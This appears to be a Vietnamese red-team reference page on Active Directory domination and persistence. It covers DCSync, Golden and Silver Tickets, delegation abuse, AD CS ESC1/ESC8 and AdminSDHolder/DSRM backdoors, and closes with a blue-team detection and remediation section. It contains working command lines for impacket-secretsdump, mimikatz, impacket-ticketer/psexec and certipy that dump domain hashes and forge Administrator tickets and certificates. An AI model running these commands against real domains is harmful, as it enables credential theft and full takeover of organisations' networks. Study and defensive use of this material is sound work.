---
description: "Kỹ thuật chiếm quyền tối cao và duy trì truy cập bền vững trong Active Directory: DCSync, Golden Ticket, Silver Ticket, Kerberos Delegation, AD CS (ESC1/ESC8) và AdminSDHolder."
---

# AD Persistence & Domination

Khi đã sở hữu quyền **Domain Admin** hoặc tài khoản có đặc quyền tương đương trên Active Directory, mục tiêu cuối cùng của pha này là trích xuất toàn bộ cơ sở dữ liệu mật khẩu của miền (**`NTDS.dit`**) và thiết lập cơ chế duy trì truy cập bền vững ở tầng định danh.

---

## 1. DCSync Attack (`T1003.006`)

Thay vì đăng nhập trực tiếp vào Domain Controller và sao chép tệp `NTDS.dit` từ ổ đĩa, **DCSync** giả lập hành vi của một Domain Controller hợp pháp thông qua giao thức nhân bản **MS-DRSR (Directory Replication Service Remote Protocol)** để yêu cầu DC gửi trực tiếp NTLM Hash và Kerberos Keys của bất kỳ tài khoản nào (đặc biệt là **`krbtgt`** và **`Administrator`**).

* **Điều kiện cần:** Tài khoản có quyền Domain Admin, Enterprise Admin, hoặc được gán hai quyền ACL đặc biệt trên đối tượng Domain: `DS-Replication-Get-Changes` và `DS-Replication-Get-Changes-All`.

```bash
# Từ máy tấn công Linux bằng Impacket secretsdump.py
impacket-secretsdump corp.local/Administrator:'Password123'@10.10.10.10 -just-dc-user krbtgt
impacket-secretsdump corp.local/Administrator:'Password123'@10.10.10.10 -just-dc-ntlm
```

```cmd
:: Từ Windows bằng Mimikatz
mimikatz.exe "lsadump::dcsync /domain:corp.local /user:corp\krbtgt" "exit"
```

---

## 2. Golden Ticket & Silver Ticket (`T1558.001`, `T1558.002`)

### 2.1. Golden Ticket (Giả mạo vé TGT — Toàn quyền miền)
Sử dụng **NTLM Hash** hoặc **AES-256 Key** của tài khoản **`krbtgt`** (lấy từ bước DCSync) để tự ký phát hành một vé **Ticket Granting Ticket (TGT)** hợp lệ với quyền `Domain Admin` (RID `500`, nhóm `512`, `513`, `518`, `519`):

```cmd
:: Tạo và nạp trực tiếp Golden Ticket bằng Mimikatz (lấy Domain SID qua lệnh whoami /user)
mimikatz.exe "kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-1234567890-123456789-987654321 /aes256:<krbtgt_aes256_key> /ptt" "exit"
```

```bash
# Tạo Golden Ticket từ Linux bằng Impacket ticketer.py
impacket-ticketer -nthash <krbtgt_nt_hash> -domain-sid S-1-5-21-1234567890-123456789-987654321 -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@dc01.corp.local
```

### 2.2. Silver Ticket (Giả mạo vé TGS — Quyền trên một dịch vụ cụ thể)
Sử dụng NTLM Hash của một tài khoản máy tính (`SRV01$`) hoặc tài khoản dịch vụ để tự ký vé **TGS** truy cập trực tiếp vào dịch vụ trên máy chủ đó (`CIFS`, `HTTP`, `MSSQLSvc`) mà **không cần giao tiếp với Domain Controller** (né hoàn toàn log TGS trên DC).

---

## 3. Lạm dụng Kerberos Delegation (`T1558`)

Cơ chế **Kerberos Delegation** cho phép một máy chủ dịch vụ (ví dụ Web Server) mạo danh người dùng để truy cập tài nguyên ở máy chủ backend khác (ví dụ Database/File Server).

| Loại Delegation | Cơ chế & Điểm yếu khai thác |
| :--- | :--- |
| **Unconstrained Delegation** | Máy chủ lưu trữ bản sao TGT của bất kỳ ai kết nối tới nó trong bộ nhớ `lsass.exe`. Red Team chỉ cần ép tài khoản máy của Domain Controller (`DC01$`) xác thực sang máy chủ này (qua **PetitPotam** hoặc **PrinterBug**) để lấy TGT của DC và chạy **DCSync**. |
| **Constrained Delegation** | Giới hạn dịch vụ chỉ được mạo danh tới một danh sách SPN chỉ định (`msDS-AllowedToDelegateTo`). Nếu cấu hình bật *Protocol Transition* (`TRUSTED_TO_AUTH_FOR_DELEGATION`), Red Team dùng `Rubeus s4u` / `impacket-getST` giả mạo vé của `Administrator` tới dịch vụ đích. |
| **Resource-Based Constrained Delegation (RBCD)** | Nếu tài khoản hiện tại có quyền ghi (`GenericWrite` / `GenericAll`) trên thuộc tính `msDS-AllowedToActOnBehalfOfOtherIdentity` của một máy tính đích, Red Team có thể tự thêm một tài khoản máy ảo vào thuộc tính đó và thực hiện chuỗi `S4U2Self + S4U2Proxy` để chiếm quyền quản trị máy đích. |

---

## 4. Khai thác AD CS (ESC1 & ESC8) (`T1649`)

* **ESC1 (Enrollee Supplies Subject):** Khi một Certificate Template cho phép người đăng ký tự chỉ định **Subject Alternative Name (SAN)** và cấp quyền đăng ký cho `Domain Users`, Red Team có thể xin cấp chứng chỉ dưới danh nghĩa `Administrator@corp.local` và dùng chứng chỉ đó để yêu cầu vé TGT:
  ```bash
  # Xin chứng chỉ mạo danh Administrator và lấy NTLM Hash qua PKINIT
  certipy req -u 'user@corp.local' -p 'Password123' -dc-ip 10.10.10.10 -ca 'corp-DC01-CA' -template 'VulnTemplate' -upn 'administrator@corp.local'
  certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
  ```
* **ESC8 (NTLM Relay to AD CS HTTP Endpoints):** Chuyển tiếp xác thực NTLM của Domain Controller (ép qua PetitPotam) tới giao diện web đăng ký chứng chỉ (`http://ca.corp.local/certsrv/certfnsh.asp`) để nhận chứng chỉ xác thực của `DC01$`, từ đó thực hiện **DCSync**.

---

## 5. Duy trì Truy cập qua ACL & `AdminSDHolder` (`T1098`)

* **Lạm dụng `AdminSDHolder`:** Trong Active Directory, tiến trình nền **`SDProp`** chạy mỗi **60 phút** sẽ tự động sao chép danh sách quyền truy cập (ACL) của đối tượng `CN=AdminSDHolder,CN=System,DC=corp,DC=local` đè lên toàn bộ các nhóm đặc quyền (`Domain Admins`, `Enterprise Admins`, `Administrators`). Nếu Red Team thêm quyền `GenericAll` cho một tài khoản thường vào `AdminSDHolder`, tài khoản đó sẽ tự động được khôi phục quyền quản trị mỗi giờ ngay cả khi bị gỡ khỏi nhóm `Domain Admins`.
* **DSRM (Directory Services Restore Mode) Abuse:** Chỉnh sửa giá trị Registry `DsrmAdminLogonBehavior = 2` trên Domain Controller để cho phép đăng nhập mạng vào DC bằng mật khẩu cục bộ DSRM.

---

## Góc nhìn Phòng thủ (Blue Team Detection & Remediation)
* **Dấu hiệu hành vi:**
  * **Windows Event ID `4662`** trên Domain Controller với thuộc tính chứa GUID `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` (`DS-Replication-Get-Changes`) hoặc `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` (`DS-Replication-Get-Changes-All`) phát sinh từ một IP không phải Domain Controller.
  * Vé Kerberos (`4768` / `4769`) có thời hạn hiệu lực bất thường (mặc định 10 giờ, trong khi Golden Ticket tạo mặc định thường để 10 năm) hoặc dùng mã hóa yếu `RC4`.
* **Khắc phục & Khôi phục sau sự cố:**
  * Khi nghi ngờ lộ hash `krbtgt`, bắt buộc **đổi mật khẩu `krbtgt` 2 lần liên tiếp**, cách nhau tối thiểu **10 giờ** (để vô hiệu hóa toàn bộ Golden Ticket đang lưu hành).
  * Bật **EPA (Extended Protection for Authentication)** và **HTTPS** cho AD CS Web Enrollment; chặn giao thức ép xác thực RPC (EFSRPC / Print Spooler) trên Domain Controller.